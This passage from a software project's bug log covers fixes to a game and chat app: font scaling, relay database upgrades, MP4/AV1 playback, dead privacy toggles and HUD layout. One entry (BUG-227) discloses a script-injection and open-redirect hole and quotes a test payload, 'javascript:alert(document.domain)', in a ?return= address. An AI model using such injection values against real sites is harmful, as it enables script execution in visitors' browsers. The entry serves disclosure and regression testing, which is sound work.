- **Today's single top row at each size** (navigation.md section 7's second need, until the double menu's More arrives in navigation rung 2), measured by `font_size_top_row_rows_at_each_size`: on the operator's 2560x1440 screen it stays one row at 100% and 150% (2,560 and 1,707 points across) and wraps to two at 200% (1,280 points: 71 points tall, 9.9% of the screen's height, the same picture as today's restored 1280x720 window at 100%). In the 1280x720 window it wraps to three rows at 150% (853 points: 99 points tall, 20.6% of the height) and at 200% (640 points: 105 points tall, 29.2%). Nothing is cut off or drawn over at any size: the row wraps (`horizontal_wrapped`) and keeps the help button's and the bell's corner clear. So the largest size is sane but costly in the small window, where the menu and the bottom strip take about a third of the height; the row's own Aa button (icons only) is the way out today, and More (navigation rung 2) is the real fix. The test holds these counts as a ratchet, so a new button that adds a row shows there. Seen in the snapshots, two more things that only the small window shows at 200% (640 by 360 points, the same as a 640-pixel window at 100%): the bottom strip's warning wraps to three lines, so the two bars together take about 45% of the height; and the Settings page's rows are wider than 640 points, so the right of each card runs off the window. Both are layouts for narrow windows, which the More rung and the pages' own work answer, not the scale.
- **Since navigation rung 2 (2026-11-03) the top menu is two rows that never wrap**, and the same test now holds that: at every size in both windows its words sit on exactly two lines, 89 points tall (6.2% of the operator's screen at 100%, 12.4% at 200%; in the 1280x720 window 12.4% at 100%, 18.5% at 150% and 24.7% at 200%), and nothing is drawn past the right edge. What does not fit goes under More: all eight categories fit on his screen at every size and in the small window at 100%; in the small window More takes three at 150% (853 points) and five at 200% (640 points), and the longest second rows (six pages) fit everywhere (`escape_menu_tests.rs`, `more_takes_what_does_not_fit_never_a_third_row`, prints the counts).
- **The website waits for navigation rung 5.** Its menu keeps the fixed size `web/shared/shell.js` gives it ("fixed so global font-size slider doesn't break nav") until rung 5 gives it More; the website's own text-size control is unchanged. Its unit (pixels, 10 to 55) differs from the app's percent: a question for rung 5.
- **Tests.** `gui::font_size::tests`: `the_setting_reaches_the_scale` (150% and 200% give 1.5 and 2 pixels per point, a line of text that many times taller, 2560 pixels as 1707 and 1280 points), red with `before_frame` doing nothing ("Font Size 150% drew at 1 pixels per point"); `the_frame_loop_sets_the_size_before_the_main_pass` (lib.rs calls it between the window's input and the pass), red with the call replaced by `false`; `the_size_keys_step_the_setting_and_stay_out_of_the_page`, red with `before_frame` doing nothing. `gui::screen_surface::tests::font_size_leaves_a_wall_screen_at_its_own_scale`, red without the screen's keyboard zoom turned off ("Ctrl and = zoomed the wall screen to 1.1 pixels per point"). Snapshots `settings_appearance_100`, `_150`, `_200` (2560x1440) and `top_row_150_at_720`, `top_row_200_at_720` (1280x720), each asserting it was drawn at the pixels per point it asked for.
- **In the running game (2026-11-03).** `just verify-runtime` passed at 100% and again with the rig's config at 200% (3/3 vantages each, no panics): at 200% the HUD (health, credits, the quest line, the clock and power block, the hotbar, the mothership marker, still on its target) is twice the size over an unchanged world. `just verify-screens` passed 13/13 with its rig at 200%: the wall screens show their pages at their own scale, and the dev IPC's `find` and clicks through them still land; the floating machine cards (Wall screen, Desk, Chair) grow with the HUD, as HUD.
- **Lesson.** A setting is only wired when something other than its page and its save reads it. The same scan found two more toggles that do nothing (BUG-234, BUG-235), and the 200% run showed one HUD collision that is there at 100% too (BUG-236).

## BUG-226: the server's own announcements were stored in #general, not the channel they were posted to (FIXED 2026-11-02, found 2026-11-02; since v0.119.0, when announce.rs was written)

**Found by** the front door build agent (2026-11-02), reading which #announcements posts the front door's filter would take ("the Deploy Bot's and the server's own"). Not operator-reported.
- **The defect.** `src/relay/handlers/announce.rs` `announce_to` broadcast a server announcement with `channel: "announcements"` but persisted it with `Storage::store_message`, which writes no `channel_id`, so the column's ALTER default (`'general'`) put it in #general's history. People connected at the time saw it in #announcements; anyone loading history later found it in #general, and `GET /api/messages?channel=announcements` (and so the front door) never had it. Every caller was affected: `POST /api/v2/announce`, the agent override and the agent claim announcements.
- **FIXED.** It stores through `store_message_in_channel(&chat, channel)`, the call the bot route (`api.rs` `send_message`) already used. Held by `relay::front_door::tests::the_front_door_shows_only_the_bots_and_the_servers_release_posts`, seen red with the old call: "the server's own release post is a card: [\"0.12.0\", ...]", no 0.13.0.
- **Not fixed: posts already stored.** A live server's earlier server announcements stay in #general's history. They are system notices (agent overrides and claims), so moving them was not judged worth a migration; nothing reads them as releases.
- **Lesson.** `store_message` writes no channel, so it is right only for a message that belongs to no channel: its one other caller, `relay.rs` `broadcast_and_store`, stores the lockdown's system notice. A chat line goes through `store_message_in_channel`.

## BUG-227: the front page's welcome step followed any ?return= address, a javascript: one included (FIXED 2026-11-02, found 2026-11-02; since v0.196.0, when the welcome step was written)

**Found by** the front door build agent (2026-11-02), porting the welcome step (`/?welcome=1`, where the chat sends a visitor with no key) into the new front page. Not operator-reported.
- **The defect.** The old `web/pages/index.html` did `location.replace(params.get('return') + '#joined')` with whatever `?return=` held. So `https://united-humanity.us/?welcome=1&return=javascript:...` ran the attacker's script on the site's own origin the moment a person typed a name and pressed Join the community (the site's policy allows inline script, and a `javascript:` address is inline script), where the browser keeps a person's keys and recovery backup; `?return=https://elsewhere` sent them off the site, an open redirect wearing the site's address.
- **FIXED** in `web/pages/index-app.js` `wireWelcome`: only a path of this site (`/` then letters, digits, `_`, `-` and `/`, never `//`) is followed; anything else goes to `/chat`. Held by `scripts/tests/front-door-web.test.js` test 10 (`javascript:`, an `https://` address, `//host`, and a quote are each sent to `/chat#joined`), seen red with the check taken out: "return=javascript:alert(document.domain) is not followed / + 'javascript:alert(document.domain)#joined'".
- **Not seen used.** Nothing in the repo links the step with any `return` but `/chat`.
- **Lesson.** An address read from the address bar and handed to `location` is a script injection unless it is checked to be a path of this site: grep for `location.replace(` and `location.href =` fed from `URLSearchParams` when touching a page.

## BUG-228: an MP4 holding AV1 video cannot play, and the screen shows the container reader's own words (FIXED 2026-11-03, found 2026-11-02)

**Reported by the operator** (2026-11-02, a screenshot): Play here on a video posted in chat, `WH40KMarriahCareymp4.mp4`, said "This video cannot play in the app: not a WebM/Matroska file we can read: unexpected element found. Expected: Ebml Found: Unknown. Download it to watch it in another player."
- **What the file is.** His run.log at 2026-11-03T01:52:20Z (UTC): `media: no decoder for AV1 video: No suitable transform was found to encode or decode the content. (0xC00D5212)`, then `Windows cannot play ... either: This computer has no decoder for this video (AV1).` So it is an MP4 whose video is AV1. Windows' own decoders play AV1 only with Microsoft's AV1 Video Extension, which this computer does not have. The app's own player decodes AV1, but it reads only the WebM/Matroska container.
- **Defect 1, the words.** `media::probe` returns our Matroska reader's error when Windows also refuses, and `MediaError::Demux` prints the reader's message (`src/media/mod.rs`, the Display impl). A person is shown "Expected: Ebml Found: Unknown", which says nothing they can use. It should say what the file is (an MP4 with AV1 video) and what will play it.
- **Defect 2, two roads.** Chat's Play here (`src/gui/widgets/video_view.rs` `poll`, through `src/gui/pages/chat/public_files.rs` `ChatVideo::start`) calls `VideoPlayer::open` directly. The in-world screens go through `transcode::begin_ingest` (`src/engine/screens/video.rs`), which converts a file through the person's own ffmpeg when the player refuses it. So a chat video never gets the conversion that a screen would give the same file.
- **Defect 3, the gap.** AV1 is the codec our player is built for; only reading the MP4 box structure is missing. Video sites commonly hand out AV1 in MP4. The sound in such a file is Opus (which our player decodes) or AAC (which the computer's own decoder plays, the way an ordinary MP4 plays today). Before building, add a dated line on the MP4 container itself to docs/reference/findings/2026-09-19-video-codec-licensing.md, which covers H.264 and AAC but not the container.
- **The fix.** One road for every video (`begin_ingest`), plain words naming the container and the codec, and an MP4 reader that feeds AV1 to our own decoder, with tests on a real AV1-in-MP4 fixture: one with Opus sound, and one with AAC sound.
- **The finding first** (`docs/reference/findings/2026-11-03-mp4-container.md`): no pool licenses the MP4 container (Via LA, Access Advance and Sisvel list none), the MPEG-4 Systems pool that once reached the first MP4 format stopped licensing by 2011, the two base-format patents tied to it expired in 2018, and AOMedia's AV1-in-ISOBMFF binding is one of its royalty-free Final Deliverables. Open: the 2026 edition of ISO/IEC 14496-12 says patents were declared, and ISO's database refuses automated reading (a ten-minute check by a person, named there).
- **Done (2026-11-03).** The gap: `src/media/mp4.rs` reads the container through `mp4-atom` 0.17.0 (MIT OR Apache-2.0), every box decoded to a type; the sample list is ours, every count checked against the file's length (a chat video is a stranger's file). AV1 goes to rav1d, Opus to our decoder (its priming cut where the edit list says), AAC and any other sound to Windows's own decoder (`system::probe_sound`, `SystemAudio`); without one the picture plays silent and says so. Fragmented MP4 reads too, and a seek lands on the listed keyframe. Two roads: `widgets/video_view.rs` runs `begin_ingest_as` on the fetch's worker (chat's Play here and the Media page alike), converting beside the temporary copy and deleting the result with it; Play here is offered for MP4 on every computer. The words: `media::probe` returns `MediaError::Unplayable` with `media::kind::FileKind` when nothing plays a file ("This file is an MP4 file with H.265 video and AAC sound, which this app cannot play as it is."), the window adding what will play it; a reader's own message goes only to the log.
- **Tests**, each seen red first: `media::mp4::tests` (every sample where ffprobe found it, a fragmented copy reads alike, seeks land on keyframes, a stranger's file cannot make us build without limit, a non-MP4 goes on), `media::tests` (`an_av1_mp4_plays_through_our_own_decoder`, the Opus length and tone, a seek, `an_av1_mp4_with_aac_sound_plays_its_sound_through_windows`, `a_file_nothing_here_plays_is_named_in_plain_words`), `gui::pages::chat::public_files::tests` (`play_here_plays_an_av1_mp4_through_our_own_decoder`: with the code before the fix planted back it showed the operator's screenshot word for word; `a_video_nothing_here_plays_is_named_in_plain_words`). Fixtures: `tests/fixtures/media/sliding-bar-av1-{opus,aac,fragmented}.mp4`, recipes 5 to 7 of `scripts/make-media-fixtures.sh`.
- **The website** needs nothing: a posted video plays in the browser's own player, which reads MP4 itself and plays AV1 where the browser has a decoder, and its card already says "This browser cannot play this video." where it has none.

## BUG-230: a relay upgrade step that fails is treated as a corrupt database: the live file is moved aside and an older backup put in its place (FIXED 2026-11-03, found 2026-11-02; since the 2026-05-21 recovery work)

**Found by** the migration review of chat access (2026-11-02), reading `Storage::open_resilient` in `src/relay/storage/mod.rs`. Not operator-reported, and never seen on a live server.
- **The defect.** `open_resilient` sends ANY error from `open_and_verify` to recovery. That includes an upgrade step in `Storage::open` that fails because of the code (an ALTER that refers to a missing column, a DROP that SQLite refuses), not only a damaged file. Recovery quarantines the live file as `relay.db.corrupt-<time>` and copies the newest backup into place. That backup fails the same step, so the relay still refuses to start, and each restart moves another file aside.
- **Why it matters.** Once the code is fixed and deployed, the relay opens the restored backup and starts on it. Everything since that backup was taken (up to the backup interval) is silently gone from the running server, and the real newest data sits in the first `.corrupt` file, where only someone who knows to look will find it. BUG-046's class of upgrade failure would have become a quiet rollback instead of a loud stop.
- **The fix.** Tell the two apart. A file that will not open as a database, or fails `PRAGMA quick_check`, goes to recovery as now. An upgrade step that fails on a healthy file stops the relay with the step named, the file untouched. Test both with a real file: a damaged one is restored; a healthy one whose upgrade fails is left byte for byte as it was.
- **Guarded meanwhile.** The chat access upgrade (2026-11-02) runs as one transaction and was replayed on both live servers' schemas by the migration review, so it does not reach this path.
- **Done (2026-11-03): the start is two phases, and only the first can call a file damaged.** `Storage::open_resilient` (`src/relay/storage/mod.rs`) first CHECKS the file read-only: `PRAGMA quick_check` on a `SQLITE_OPEN_READ_ONLY` connection, nothing written (no file yet is a new database). quick_check, not integrity_check: it reads every page, b-tree, freelist and record, which is the damage a disk does, while integrity_check adds the index-against-table check, many times slower on a large file at every start, and the damage it adds is repaired in place with `REINDEX`, where a restored backup would lose everything since it was taken. Damage is SQLITE_NOTADB, SQLITE_CORRUPT, or quick_check listing a problem (`Checked::of_error`, `src/relay/storage/start.rs`), and only damage goes to recovery. Any other error from the check (CANTOPEN, PERM, BUSY, IOERR, READONLY) says the file could not be read, not that it is wrong: the start stops with nothing moved (`OpenFailure::NotChecked`). A healthy file goes to `Storage::open`, the upgrade; any error from it stops the start with the step named and the file as it was (`OpenFailure::UpgradeFailed`).
- **The whole upgrade is one transaction** (`UpgradeTransaction` in start.rs), not only the chat access step. The older ALTERs DID half-upgrade a file: each step committed on its own, so a failure or a crash part way kept the steps before it, and some multi-statement steps would then be skipped for good by their probes (the two-ALTER `reply_to` step, the four `max_uploads_per_user_*` ALTERs and the copy of the old limit into them, the two `max_uploads_per_user`/`max_total_upload_mb` ALTERs). Now BEGIN IMMEDIATE comes after `PRAGMA journal_mode=WAL` (which SQLite cannot run in a transaction, and which changes nothing on a relay database, all already WAL) and COMMIT after the last step; a `?` that returns early drops the transaction, which undoes every step. The roles steps' and the chat access step's own BEGIN/COMMIT went (no nested BEGIN in SQLite). The DROP migrations' `PRAGMA wal_checkpoint(TRUNCATE)`, which SQLite refuses inside a transaction, runs once after the commit (`scrub_wal`). While the upgrade runs, a commit hook (rusqlite's `hooks` feature, added) refuses every commit but its own: SQLite answers a full disk or an I/O error by undoing the whole transaction at once, and in a step whose error is ignored (the ALTER-if-missing loops, the search index rebuild) the steps after it would otherwise commit one by one. The step is named without a label: `UpgradeFailed`'s `From<rusqlite::Error>` is `#[track_caller]`, so it records the `?` that returned (`src/relay/storage/mod.rs:1292`). `Storage::open` returns `UpgradeFailed`, so every migration test's `{e:?}` now shows the step too. Outside the transaction, after the open, the start runs only idempotent upkeep that re-runs at every start (the DID fingerprint backfill, the expiry sweeps, the owner's role, settling uploads, the default channels); none is skipped by a probe, so none can leave a half-upgrade.
- **Recovery itself, two holes closed on the way.** A backup must hold a relay database (`is_restorable_backup`: an empty file opens as an empty database and passed quick_check, so a zero-byte newest backup would have started the relay on nothing, a wipe dressed as a recovery). And the restore no longer moves the live file away before the copy: the backup is copied beside it as `relay.db.restoring` and checked, the damaged file is hard-linked (or copied) to `relay.db.corrupt-<time>` with its -wal moved beside it, and the copy is renamed over `relay.db`, so `relay.db` is never missing. Before, a copy that failed (a full disk) left no `relay.db`, and the next start made a fresh, empty one. Two restores in one second get distinct `.corrupt` names.
- **What the operator sees** (`OpenFailure::lines`, one journal line each, then the panic with the same words, which Host a node shows too): `DATABASE UPGRADE FAILED: the relay did not start. <path> is healthy (it passed its check), but this release (v<version>) could not upgrade it.` / `The step that failed: src/relay/storage/mod.rs:1292 (error in view read_only_channels after drop column: no such column: read_only).` / `Nothing in the database was changed: the upgrade is one transaction, and it was undone. No file was moved and no backup was restored.` / `What to do: run the previous release again (it still opens this file as it is), and report the step above so the upgrade can be fixed. Do not restore a backup over this file: it holds the newest data.` The other cases and what to do: docs/INCIDENT-PLAYBOOK.md, "The relay will not start after an update" (new).
- **Tests** (`relay::storage::resilient_open_tests`, all through `open_resilient`, the start's own path), each seen red: `a_healthy_file_whose_upgrade_fails_is_left_as_it_was` (the v0.1456 dump, WAL mode, a view over `read_only` so SQLite refuses the DROP, its backup the same file from before its newest line; started twice: no `.corrupt` file, every byte as it was, no -wal left, the newest line still there, the error names the step). Red on the code before: "the first start: the file is not moved aside" (left: ["relay.db.corrupt-1793713598"], right: []); with the start told apart but the one transaction taken out: "every byte of the file is as it was (974848 bytes before, 1003520 after)". `a_damaged_file_is_still_restored_from_the_newest_backup` (garbage pages mid-file, and a file cut at half): green before, as it should be; red with the check's verdict planted wrong (damage sent to the upgrade): "garbage pages: the backup is what opened" (left: 0, right: 1), the upgrade ran through the damaged pages without a word. `a_file_that_cannot_be_read_is_not_damage` (a folder at `relay.db`): red before ("it does not open": the folder was moved aside and the backup started). `an_empty_backup_is_not_restored`: red before (left: 0, right: 1). `a_table_the_upgrade_drops_is_scrubbed_once_it_commits`: red with the checkpoint after the commit taken out. `chat_access_tests.rs` `the_upgrade_is_all_or_nothing` is red the same way as on 2026-11-02 with the one transaction taken out. `relay::storage::start::tests::a_transaction_ended_early_lets_nothing_after_it_commit` (the transaction ended by hand, as SQLite ends it on a full disk): red with the commit hook not registered, "a step after the early end does not commit".

## BUG-231: two compiles finishing at once tore the build slot's memory ledger, and one torn line held lint compiles for an hour (FIXED 2026-11-02, found 2026-11-02; since the build slot was written, 2026-10-23)

**Found by** the orchestrator, when the chat access merge's warnings ratchet sat for 55 minutes. `just build-slot-status` showed four lint compiles (page_parity_lint, engine_wiring_lint, terminology_lint, account_sql_lint) each "needs 1162083054.4 GB".
- **The defect.** `record_peak` in `scripts/build-slot/hos-build-slot.rs` appended its line with `writeln!` on an unbuffered file. That writes each piece of the format separately, so two compiles finishing in the same instant interleaved their pieces. The machine's ledger (`%LOCALAPPDATA%\HumanityOS\build-slot\peaks.txt`) held 29 torn lines from one day. The reader took the third field of any line naming the kind, so the torn `1793679699 other-check-relay 1081793679699  0other-check-relay 40  108 0 039` became an expected peak of about 1.1 billion GB for every other-check-relay compile. Nothing fit, and each waited out the full 60-minute ceiling.
- **The fix.** `ledger_line` formats the whole line, and `append_ledger_line` writes it in one write to a file opened for appending. `ledger_peak` reads only lines with exactly the six fields written, and a peak under 1 TB. The 29 torn lines were dropped from this machine's ledger (a copy kept beside it as `peaks.txt.before-clean`).
- **Tests.** `ledger_lines_appended_together_never_tear` has eight threads append 400 lines each. Red with the old write planted back (1,513 of 3,200 lines torn), green three runs in a row after the fix. `a_torn_ledger_line_is_not_a_peak` uses two real torn lines from the ledger. Run them with `rustc --test --edition 2021 scripts/build-slot/hos-build-slot.rs`.

## BUG-232: the Civilization page's "most active channel" was always #general, and would have named a members' channel to anyone (FIXED 2026-11-03, found 2026-11-02)

**Found by** the chat channels agent (2026-11-02), renaming #general, in `src/relay/storage/civilization.rs`. Not operator-reported.
- **The defect.** `get_civilization_stats` asked `SELECT channel FROM messages GROUP BY channel`. `messages` has no `channel` column (it is `channel_id`), so the query failed every time and `.unwrap_or_else` put the fallback in its place: the page always said #general (now #global), whatever was busiest. The same class as the dashboard's task counts (`FROM tasks`) and follows, found in this file before.
- **And a privacy edge.** `/api/civilization` is public. Fixed naively, it would name the busiest channel of all, members-only ones included: a channel's name is its members' to share (docs/design/chat-access.md).
- **The fix.** The busiest channel anyone may read: `messages` joined to `channels` where `read_level = 'anyone'`.
- **Test.** `the_most_active_channel_is_the_busiest_one_anyone_may_read`: #feedback (Anyone) with two lines and #team (Members) with five; it must name #feedback. Red with the old query ("global", the fallback) and with the join removed ("team").

## BUG-233: fourteen fantasy spells are castable by every player in every world, with nothing on screen saying they are magic (OPEN, found 2026-11-03)

**Found by** the respawn and revival design agent (2026-11-03), reading the code for docs/design/respawn-and-revival.md section 4.1. Not operator-reported. Checked by the orchestrator: `AbilityDef::skill_gate_met` treats a level-1 gate as open to everyone (crates/humanity-systems/src/abilities.rs, "baseline-open"), and data/abilities.csv's header still describes a Real mode that has not existed since 2026-07-16.
- **The defect.** data/abilities.csv has 94 `fantasy` rows in eleven schools that are not skills. The `flavor` column is parsed and printed and filters nothing. Every row whose gate is level 1 or below reaches the HUD's 1 to 9 bar, so Fireball, Ember Shot, Ice Bolt, Rock Throw, Lightning Bolt, Gust, Shadow Bolt, Smite, Magic Missile, Telekinesis, Cauterize, Heal, Purify and Holy Light are castable in the fleet's world today, unlabelled.
- **Why it matters.** The fleet's setting is realistic-first, and the game teaches real skills (docs/design/two-realities.md): a player must always know what is real. Healing spells beside real first aid blur exactly that line.
- **The fix waits on his answer** to the design's magic question (respawn-and-revival.md section 4 and question 8; recommended: no magic in the fleet's world, a clearly marked magic layer a world can turn on, Dev mode still showing everything). Then the design's rung 2: magic labelled and gated by the world, with a test that a fleet world offers no fantasy row.

## BUG-234: Settings > Appearance > Dark Mode changes nothing (OPEN, found 2026-11-03)

**Found by** the BUG-225 agent (2026-11-03), scanning for other settings that, like Font Size, are saved and loaded and read by nothing else. Not operator-reported.
- **The defect.** `settings.dark_mode` is bound to the Dark Mode toggle (`src/gui/pages/settings.rs` `draw_appearance_content`), saved and loaded (`src/config.rs`), and read nowhere else: `Theme::apply_to_egui` always starts from `Visuals::dark()`, and `data/gui/theme.ron` holds one palette. Its description promises "Off = light theme".
- **The fix** is a decision first: build a light theme (a second palette in `theme.ron`, the theme editor covering both, the website's `theme.css` generated for both), or take the toggle out until there is one. Until then its words should not promise what it does not do.
- **Held meanwhile** by `tests/settings_used_lint.rs` (2026-11-03): `dark_mode` is its one `KNOWN_OFFENDERS` entry, and the lint fails once it is read (or its toggle goes) until the entry is deleted.

## BUG-235: Settings > Privacy > "Profile Visible to Others" changes nothing (FIXED 2026-11-03 by removal, found 2026-11-03)

**Found by** the BUG-225 agent (2026-11-03), in the same scan. Not operator-reported.
- **The defect.** `settings.profile_visible` is bound to the toggle (`src/gui/pages/settings.rs` `draw_privacy_content`, with the hint "Whether other players can open and view your profile page."), saved and loaded (`src/config.rs`), and read nowhere else: nothing sends it to a server or checks it before a profile is shown. A person who turns it off is told their profile is hidden and it is not. The switches that do act are the privacy tier's two (`hide_presence`, `directory_unlisted`, `src/gui/pages/privacy.rs`).
- **Why it matters.** A privacy control that does nothing is worse than none (the 2026-10-09 rule: protect the users, safe by default). The same shape as the "Show Online Status" toggle that the privacy tiers replaced in 2026-08 ("written to config and read by NOTHING", the comment above it).
- **FIXED (2026-11-03): the false promise is removed in both apps, and the Privacy section says what others can see.** The orchestrator's call: remove it now rather than leave it while a real one is designed.
  - *Desktop.* The toggle, its words, `SettingsState::profile_visible`, `AppConfig::profile_visible` and its save and load are gone (an old config's field is ignored and the next save drops it: `settings_that_used_to_vanish_now_round_trip`, whose "a private profile must STAY private" passed for a field nothing read, now asserts that instead). `scripts/rig-graphics.js` no longer lists it.
  - *Website.* Settings > Privacy had five switches of the same kind, saved in the browser (`humanity_settings`) and read by nothing: Who Can Message Me (Everyone, Friends Only, Nobody), Show Online Status, Read Receipts, Show in Discovery, and Local-Only Storage. Someone who picked Nobody, or turned their status off, was told they were protected and was not. All five, and their defaults in `web/shared/defaults.js`, are gone.
  - *The words, by key (`privacy.*` in data/i18n/en.json), the same in both apps.* Each switch says what it hides: "Show others when I am online" off means never online, no last-seen time kept, no typing, joining or leaving signals, while still in the people list as offline; "List me in the public member directory" off means out of the directory and its search, every linked server drops its copy of the profile, and a lookup by key finds nothing, and it does not hide the name or the profile from the people on a server the person uses. Then "What everyone on a server you use can always see": the name, key and role in its people list; the profile there (name, bio, picture, banner, links, and pronouns, location and website unless kept for friends); and channel posts, readable by anyone on the internet in a channel open to Anyone, and passed on by a federated channel; ending "No switch here hides these from the people on a server you use." Every fact is traced to its code in the comment on `privacy::draw_privacy_content`. The website's Settings > Privacy shows the same keys and says where its switches are (the privacy level chosen at the first chat, the directory switch on the Profile page, who can reach you under the chat's Safety button).
  - *Words corrected on the way, each a privacy claim that was not true.* The Profile page's directory line (both apps) said "left out of this server's member list" (web: "without appearing in the member list at all"), and the chat's people list (`storage/pins.rs` `list_all_users_with_keys`) still names an unlisted person: both now use `privacy.directory_does`. The first-connect privacy chooser (both apps), the desktop's Privacy intro and the Private tier's description said "your messages are end-to-end encrypted", which BUG-223 showed is untrue of channel posts: now "direct messages". The website's chat said "Change it any time from the account menu" after the choice; nothing on the website shows the choice again.
- **The design question for a real "hide my profile" (the operator's).** What it would take: a "Show my profile to: everyone / friends only" choice kept in the profile's privacy map, enforced by the relay before a profile is shown (`get_public_profile` answering a stranger with the name only), by the copy for other servers (`humanity_protocol::profile_copy::public_copy`), and by both apps' profile views ("shown to friends only"). The name and key would stay visible, since they are how a friend finds and messages the person and checks their key card. **Recommendation:** build it on the per-field rule that already exists rather than a new field: widen `FIELDS_FOR_FRIENDS` (today pronouns, location, website) to the bio, pictures, banner and links, with the one switch setting them all. The relay and the copy already enforce "kept for friends" field by field (BUG-191), so friends-only becomes server-enforced with no new mechanism, the website's per-field locks keep working, and the protocol fixture (`scripts/tests/fixtures/profile-copy-v1.json`) and both apps move together. And, safe by default (2026-10-09), let the Private tier (the default) set it: people open up what they want.
- **Found in passing, not fixed here (for the orchestrator to number).** (1) The website cannot change the privacy level after the first choice, and has no presence switch at all; only the desktop's Settings > Privacy can (parity work: a web Settings > Privacy chooser that sends `privacy_update` through the chat's socket). (2) The Spotlight tier's `promote_streaming` is read by nothing, so its promise "your live-stream status shown so viewers can find you" is unbuilt (a publicity promise, not a privacy one). (3) The website's Profile page says a locked field is "visible only to people you follow who follow you back"; follows were removed on 2026-08-24, and a friend is now someone holding the person's friendship pass.

**The class, for both.** A rough scan (every `&mut state.settings.<field>` in the Settings files, then that field's name anywhere outside `config.rs`, `gui/mod.rs` and those files) found these two among 62 bound fields (and would have found Font Size before its fix); the other eight names it listed do appear in the engine (read through `gui.settings` held in a local, or a field on a line of its own), so the scan is a pointer, not a lint. `tests/settings_persistence_lint.rs` checks that a bound setting is saved and loaded; a check that it is also READ by something other than its page and its save would have caught all three.

**The check, built (2026-11-03): `tests/settings_used_lint.rs`**, std-only, in `just lints` and CI. It finds the Settings page's files from `settings.rs` itself (every section handed on with `ui, theme, state`, 13 files today), takes every SAVED setting they bind or write (88), and looks for a read anywhere in `src/` outside test code: `<..>.settings.X` on tokens (so a path split over lines counts) or `s.X` through a local or parameter holding the settings. Not reads: the control itself (its `&mut`, its working copy, its own function), a widget elsewhere, writes, the save and load legs, and test code (items and whole test modules). On today's tree it reports Dark Mode and nothing else; Dark Mode sits in its `KNOWN_OFFENDERS` with BUG-234, a list that only shrinks, and Language is excused in `APPLIED_WHERE_SET` by the two `set_language` lines that apply it. Seen red with this bug's field restored ("profile_visible: bound in src/gui/pages/settings.rs, read by nothing but its control, its save and its load") and with Font Size's reader in `src/lib.rs` replaced by `false` (the same words for font_size).

## BUG-236: in the world, the room card and the chat feed are drawn over each other at the bottom left (FIXED 2026-11-03, found 2026-11-03)

**Found by** the BUG-225 agent (2026-11-03), in `just verify-screens`'s viewport capture of the console room, at Font Size 100% and at 200% alike (`.probe-rig/screens/runs/20261103-094329/viewport.png` and `20261103-094245/viewport.png`, in that agent's worktree). Not operator-reported.
- **The defect.** `src/gui/pages/hud.rs` paints the room purpose card ("Console room", its purpose line and its "Here: ..." actions) at fixed offsets from the bottom-left corner, and the in-game chat feed ("#general - Reconnecting in 3s...", "Sign in (Settings > Security > Unlock) to join chat.") sits in the same corner, so their lines cross and neither reads. Both are measured in points, so the overlap is the same at every Font Size; it is not the scale's.
- **The fix.** One bottom-left stack: the chat feed's block reports its height and the room card stands on it (or the card moves to the other corner), with a snapshot of the HUD in a room with the chat feed showing.
- **FIXED (2026-11-03): one bottom-left stack.** The chat feed is laid out first, in the corner, and reports its block (`hud::chat_feed_rect`, the dark backing of its one to seven lines); the room card stands on it, 8 points above (`hud::room_card_base`), its lines laid upward from there at the pitches they always had (`hud::paint_room_card`; a line the room lacks now takes no room, where the name used to float over an empty purpose line). With the feed switched off (the in-world panel's Options tab) the card goes down to the corner where it always stood. With the chat panel open (Enter) neither is drawn: the panel (`chat::draw_ingame_chat`, anchored to the same corner) covers it and the player is typing, not walking, and before this the card's lines showed past the panel's edge. "Here: ..." is words by key now (`hud.room_here`).
  - *Why this corner and not another.* Each other corner is spoken for in the world: top-left the vitals stack, which grows downward with the needs, the quest and the shared world; top-right the frame rate, the clock, the weather, the power and the altitude, and the update toast; top-centre the compass, the movement line and the notice banner; bottom-centre the hotbar; bottom-right the OpenStreetMap credit (a licence obligation, shown with the map) and the dev creature editor. Bottom-left is the "where am I, and who is talking" corner, and the stack keeps both blocks as left-aligned text there, the way they are read. The feed goes underneath because its height is the one that changes.
  - *Points, so every Font Size* (the app's zoom since BUG-225): the test checks 2560x1440 and 1280x720 points (the operator's screen at 100% and 200%), and 960x540 and 640x360 (a 1920x1080 and a 1280x720 window at 200%).
  - *Test*: `hud::corner_tests::the_room_card_and_the_chat_feed_never_overlap` (src/gui/pages/hud_corner_tests.rs; headless, no GPU: the card's three drawn lines against the feed's drawn backing, with an empty feed, one, seven and twenty messages, the feed switched off, and the panel open), seen red against the old layout: "100% (2560x1440), 0 messages: the room card [[14.8 1370.8] - [472.0 1424.8]] crosses the chat feed's block [[8.0 1384.0] - [434.0 1430.0]]".
  - *Snapshots*: `just snapshot hud_room_and_chat_100` and `hud_room_and_chat_200` (tests/snapshots/, the console room from data/rooms.ron, three messages, "Reconnecting in 3s..."), and in the running game `just verify-screens`'s console room capture (2026-11-03, `.probe-rig/screens/runs/20261103-152304/viewport.png` in the fixing agent's worktree): "Console room", its purpose and "Here: ..." stand above "#global - Reconnecting in 2s..." and its sign-in line. `just verify-runtime` passed (3 of 3 vantages, no panic).
  - *A source-text test pins the card's pick*: `engine::storey_probe::tests::the_probe_is_wired_into_the_dev_ipc_and_the_hud` reads hud.rs for the line `let current_room_info = room_card_at(...)`, so the dev IPC's storey probe reports the pick the HUD makes; moving the card kept that line word for word.
  - *Since 2026-11-13* the console room is part of the great room (docs/design/home-room-program.md, section 3), so the test and the snapshots draw the great room's card (rooms.ron `livingroom`, which carries the den's actions) instead.

## BUG-237: the website cannot change the privacy level after the first choice, and has no switch for being seen online (FIXED 2026-11-03, found 2026-11-03)

**Found by** the BUG-235 agent (2026-11-03). Not operator-reported. The privacy level (Private, Social, Spotlight) is picked once at the website's first chat and offered nowhere after; the desktop app has the tier cards and "Show others when I am online" (`hide_presence`) in Settings > Privacy, the website has neither. A web-only person cannot become harder to see later. A parity gap (CLAUDE.md "Dual-UI parity"), and a privacy one: protect the users means the way back to private is always one page away. **The fix:** the website's Settings > Privacy gets the same tier cards and the presence switch, sending the same `privacy_update`, with a test in the web battery.
- **FIXED (2026-11-03): the website's Settings > Privacy has the level cards, "Use this privacy level", the level last used, and both switches, in the desktop's words by key.**
  - *One place for the levels on the website*: `web/shared/privacy-tiers.js` (what a level sets, how a choice is kept: the level last used in `humanity_privacy_tier`, the presence switch in `humanity_hide_presence`, the directory in the profile), used by the chat's first-connect chooser and by Settings (`web/pages/settings-privacy.js`).
